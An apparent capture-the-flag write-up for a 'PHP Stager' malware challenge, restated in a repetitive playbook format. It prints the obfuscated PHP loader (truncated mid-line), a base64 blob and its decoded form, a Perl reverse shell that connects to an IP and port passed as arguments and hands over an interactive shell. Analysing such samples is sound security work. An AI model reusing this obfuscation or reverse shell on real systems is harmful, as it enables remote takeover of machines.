# PHP Stager (malware, 788 solves, 50 points)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-94D9A8C015D26EA6`
> Repository: JoanneBiltz/CTF-Writeups
> Original path: temp/malware_php_stager/README.md
> Source: https://github.com/JoanneBiltz/CTF-Writeups/blob/e31e2bc42087a4887929291f1e6dbcc2c3ed5b4c/temp/malware_php_stager/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

The download is a PHP file, similar to the last challenge with a long string of text. I was able to decode the string to php code by de-obfuscating with copy and paste in notepad++. Inside the code are two strings of base64. This decodes to: Found a uuencode decoder to get the flag.

## Concept

The download is a PHP file, similar to the last challenge with a long string of text. I was able to decode the string to php code by de-obfuscating with copy and paste in notepad++. Inside the code are two strings of base64. This decodes to: Found a uuencode decoder to get the flag.

## Objective

Reproduce the documented solution for PHP Stager (malware, 788 solves, 50 points) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

strings, file, dcode

## Phases

### exploitation: Solution

The download is a PHP file, similar to the last challenge with a long string of text. I was able to decode the string to php code by de-obfuscating with copy and paste in notepad++. Inside the code are two strings of base64. This decodes to: Found a uuencode decoder to get the flag.

Documented artifact:
function deGRi($wyB6B, $w3Q12 = '') { $zZ096 = $wyB6B; $pCLb8 = ''; for ($fMp3G = 0; $fMp3G 

$fsPwhnfn8423 = "";
$oZjuNUpA325 = "";
foreach([24,4,26,31,29,2,37,20,31,6,1,20,31] as $k){
   $fsPwhnfn8423 .= $lBuAnNeu5282[$k];
}
foreach([26,16,14,14,31,33] as $k){
   $oZjuNUpA325 .= $lBuAnNeu5282[$k];
}

/*aajypPZLxFoueiuYpHkwIQbmoSLrNBGmiaDTgcWLKRANAfJxGeoOIzIjLBHHsVEHKTrhqhmFqWgapWrPsuMYcbIZBcXQrjWWEGzoUgWsqUfgyHtbwEDdQxcJKxGTJqIe*/

$k = $oZjuNUpA325('n'.''.''.'o'.''.''.'i'.''.'t'.''.'c'.''.'n'.''.'u'.'f'.''.''.''.''.'_'.''.''.''.'e'.''.'t'.''.'a'.''.'e'.''.''.''.''.'r'.''.''.''.''.'c');
$c = $k("/*XAjqgQvv4067*/", $fsPwhnfn8423( deGRi($fsPwhnfn8423($gbaylYLd6204), "tVEwfwrN302")));
$c();

/*TnaqRZZZJMyfalOgUHObXMPnnMIQvrNgBNUkiLwzwxlYWIDfMEsSyVVKkUfFBllcCgiYSrnTCcqLlZMXXuqD

**Expected:** begin 644 uuencode.uu
F9FQA9WLY8C5C-#,Q,V0Q,CDU.#,U-&)E-C(X-&9C9#8S9&0R-GT`
`end

### exploitation: Solution (command 2)

The download is a PHP file, similar to the last challenge with a long string of text. I was able to decode the string to php code by de-obfuscating with copy and paste in notepad++. Inside the code are two strings of base64. This decodes to: Found a uuencode decoder to get the flag.

Documented artifact:
IyEvdXNyL2Jpbi9wZXJsCnVzZSBTb2NrZXQ7CiRpYWRkcj1pbmV0X2F0b24oJEFSR1ZbMF0pIHx8IGRpZSgiRXJyb3I6ICQhXG4iKTsKJHBhZGRyPXNvY2thZGRyX2luKCRBUkdWWzFdLCAkaWFkZHIpIHx8IGRpZSgiRXJyb3I6ICQhXG4iKTsKJHByb3RvPWdldHByb3RvYnluYW1lKCd0Y3AnKTsKc29ja2V0KFNPQ0tFVCwgUEZfSU5FVCwgU09DS19TVFJFQU0sICRwcm90bykgfHwgZGllKCJFcnJvcjogJCFcbiIpOwpjb25uZWN0KFNPQ0tFVCwgJHBhZGRyKSB8fCBkaWUoIkVycm9yOiAkIVxuIik7Cm9wZW4oU1RESU4sICI+JlNPQ0tFVCIpOwpvcGVuKFNURE9VVCwgIj4mU09DS0VUIik7Cm9wZW4oU1RERVJSLCAiPiZTT0NLRVQiKTsKbXkgJHN0ciA9IDw8RU5EOwpiZWdpbiA2NDQgdXVlbmNvZGUudXUKRjlGUUE5V0xZOEM1Qy0jLFEsVjBRLENEVS4jLFUtJilFLUMoWC0mOUM5IzhTOSYwUi1HVGAKYAplbmQKRU5ECnN5c3RlbSgnL2Jpbi9zaCAtaSAtYyAiZWNobyAke3N0cmluZ307IGJhc2giJyk7CmNsb3NlKFNURElOKTsKY2xvc2UoU1RET1VUKTsKY2xvc2UoU1RERVJSKQ==

**Expected:** begin 644 uuencode.uu
F9FQA9WLY8C5C-#,Q,V0Q,CDU.#,U-&)E-C(X-&9C9#8S9&0R-GT`
`end

### exploitation: Solution (command 3)

The download is a PHP file, similar to the last challenge with a long string of text. I was able to decode the string to php code by de-obfuscating with copy and paste in notepad++. Inside the code are two strings of base64. This decodes to: Found a uuencode decoder to get the flag.

Documented artifact:
#!/usr/bin/perl
use Socket;
$iaddr=inet_aton($ARGV[0]) || die("Error: $!\n");
$paddr=sockaddr_in($ARGV[1], $iaddr) || die("Error: $!\n");
$proto=getprotobyname('tcp');
socket(SOCKET, PF_INET, SOCK_STREAM, $proto) || die("Error: $!\n");
connect(SOCKET, $paddr) || die("Error: $!\n");
open(STDIN, ">&SOCKET");
open(STDOUT, ">&SOCKET");
open(STDERR, ">&SOCKET");
my $str = <<END;
begin 644 uuencode.uu
F9FQA9WLY8C5C-#,Q,V0Q,CDU.#,U-&)E-C(X-&9C9#8S9&0R-GT`
`
end
END
system('/bin/sh -i -c "echo ${string}; bash"');
close(STDIN);
close(STDOUT);
close(STDERR)

**Expected:** begin 644 uuencode.uu
F9FQA9WLY8C5C-#,Q,V0Q,CDU.#,U-&)E-C(X-&9C9#8S9&0R-GT`
`end

## Source

- Repository: `JoanneBiltz/CTF-Writeups`
- Path: `temp/malware_php_stager/README.md`
- Commit: `e31e2bc42087a4887929291f1e6dbcc2c3ed5b4c`
- URL: https://github.com/JoanneBiltz/CTF-Writeups/blob/e31e2bc42087a4887929291f1e6dbcc2c3ed5b4c/temp/malware_php_stager/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
